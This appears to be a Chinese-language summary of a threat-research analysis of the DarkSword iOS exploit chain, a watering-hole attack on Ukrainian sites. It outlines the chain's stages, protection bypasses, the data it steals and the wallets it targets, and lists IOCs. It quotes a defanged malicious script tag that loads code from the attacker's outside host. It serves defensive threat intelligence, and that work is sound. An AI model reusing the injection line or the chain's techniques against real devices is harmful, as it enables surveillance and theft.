# DarkSword iVerify 技术分析

> 来源: https://iverify.io/blog/darksword-ios-exploit-kit-explained
> 作者: Matthias Frielingsdorf (VP of Research, iVerify)
> 日期: 2026-03-19

## 概述

DarkSword 是一个**纯 JavaScript 实现的完整 iOS exploit chain 和 infostealer**，通过入侵合法网站（水坑攻击）投放。整个链不包含任何传统二进制植入或 macOS 可执行文件。

## 攻击链入口

投放域名: `novosti[.]dn[.]ua` 和 `7aac[.]gov[.]ua`（乌克兰新闻和政府网站）

恶意代码通过嵌入的 script 标签加载:
```html
<script async src="https://static[.]cdncounter[.]net/widgets.js?uhfiu27fajf2948fjfefaa42"></script>
```

`/widget.js` 创建不可见 iframe → 最终加载 `/assets/rce_loader.js`

**关键细节:** 托管在爱沙尼亚的服务器 (`static.cdncounter[.]net`) 对全球可访问，但**仅向乌克兰 IP 投放 exploit**。NGINX 显示文件最后修改于 2025-12-23。

早期阶段包含俄语注释:
```javascript
// если uid всё ещё нужен — просто устанавливаем
sessionStorage.setItem('uid', '1');
// важно для Safari
iframe.setAttribute("sandbox", "allow-scripts allow-same-origin");
```

## Exploit Chain 完整流程

### Stage 1: RCE (JSC JIT)

`rce_loader.js` 尝试加载版本特定的 exploit:
- **iOS 18.6-18.6.2:** `/rce_worker_18.6.js` + `/rce_module_18.6.js`
- **其他版本 fallback:** `/rce_worker_18.4.js` + `/rce_module.js`

**技术细节:**
- iOS 18.4-18.5: **JIT RegExp match vulnerability** → type confusion
- iOS 18.6-18.6.2: **JIT StoreBarrierInsertionPhase vulnerability** → use-after-free + type confusion

获取任意 R/W 后:
- 绕过 TPRO (Trusted Path Read-Only) 和 PAC
- 方法: 滥用 dyld 内部结构（位于可写的未受保护的栈内存中）
- 通过线程状态操控完全绕过 SPRR 和 JIT Cage

### Stage 2: Sandbox Escape (WebContent → GPU → mediaplaybackd)

部署两个组件:
- `/sbx0_main_18.4.js` — ANGLE WebGL OOB write → GPU 进程中执行代码
- `/sbx1_main.js` — COW 漏洞 → mediaplaybackd 中执行代码

**关键路径:**
1. GPU 进程通过 ANGLE 的 WebGL 操作参数验证不足被利用
2. 从 GPU 进程通过 XNU kernel → **AppleM2ScalerCSCDriver selector 1** 触发 COW 漏洞
3. COW 漏洞被利用来建立 mediaplaybackd daemon 中的任意 R/W 和任意函数调用原语

### Stage 3: Kernel Escalation + Payload (pe_main.js)

在 mediaplaybackd 中:
1. 加载 JavaScriptCore framework
2. 执行注入的 JavaScript 代码
3. 最终 kernel 提权 (`/pe_main.js`) → 内核任意内存 R/W
4. 注入内存中的 JavaScript implants 到多个系统进程

## 受影响版本

| iOS 版本 | RCE 漏洞 | 状态 |
|---------|---------|------|
| 18.4-18.5 | JIT RegExp match type confusion | 已修补 (iOS 18.6) |
| 18.6-18.6.2 | JIT StoreBarrierInsertionPhase UAF | 已修补 (iOS 18.7.3) |
| 18.7 | 使用 18.6 exploit 变体 | 已修补 (iOS 18.7.3) |

**影响估算:**
- iOS 18.4-18.6.2: ~2.215 亿设备 (14.2% iOS 用户)
- 如果所有 iOS 18 受影响: ~2.7 亿设备 (17.3%)

## Payload 数据采集范围

| 类别 | 采集数据 |
|------|---------|
| 通讯消息 | iMessage 数据库、Telegram、WhatsApp、邮件索引、通话记录、联系人交互数据 |
| 身份访问 | 设备/账号标识符、已登录账号、钥匙串、钥匙串访问组、钥匙串同步元数据 |
| 浏览器 | Safari 历史、标签页、阅读列表、Chrome 历史 |
| 系统数据 | 安装应用列表、照片元数据、剪贴板、日历、语音备忘录、提醒事项、笔记 |
| 健康数据 | 健康数据库 |
| 加密货币 | 扫描所有加密钱包应用（见下表） |
| 位置 | WiFi 网络、已知位置 |

## 加密货币钱包扫描列表

| 类型 | 搜索关键词 |
|------|-----------|
| 主流钱包 | coinbase, binance, nicegram |
| 硬件钱包 | ledger, trezor |
| 多链钱包 | trust, trustwallet, metamask, exodus, atomic, crypto.com |
| BTC | electrum, blockstream, green, breadwallet, mycelium, samourai, bluewallet, wasabi |
| ETH | imtoken, zerion, rainbow, uniswap, argent, etherscan |
| SOL | phantom, solflare, solana |
| TON | tonkeeper, tonwallet, mytonwallet |
| DeFi/Web3 | 1inch, safepal, tokenpocket, bitpay, gnosis, defi, swap, dex |
| 交易所 | kraken, gemini, bitfinex, kucoin, okx, huobi, gate.io, bybit, bitget, mexc |

## Crash Report 清理

Implant 包含代码删除 crash reports（不同 payload 目标不同目录）。

## IOCs

- `novosti[.]dn[.]ua`
- `7aac[.]gov[.]ua`
- `static[.]cdncounter[.]net`
